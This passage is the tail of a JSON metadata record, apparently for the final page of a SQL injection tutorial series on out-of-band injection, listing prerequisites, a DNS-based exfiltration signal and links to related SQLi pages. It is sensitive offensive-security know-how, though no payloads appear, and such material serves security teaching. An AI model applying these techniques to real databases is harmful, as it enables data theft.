    "DNS binary search technique"
  ],
  "prerequisites": "User-controllable input in SQL query, no parameterization, database with outbound network access",
  "signal": "None in HTTP response -- data arrives via separate DNS/HTTP/SMB channel",
  "related_pages": [
    "01-Classic-In-Band.md",
    "02-Error-Based.md",
    "03-Union-Based.md",
    "04-Boolean-Based-Blind.md",
    "05-Time-Based-Blind.md"
  ],
  "series_position": "6 of 6 (final SQLi page)"
}
```
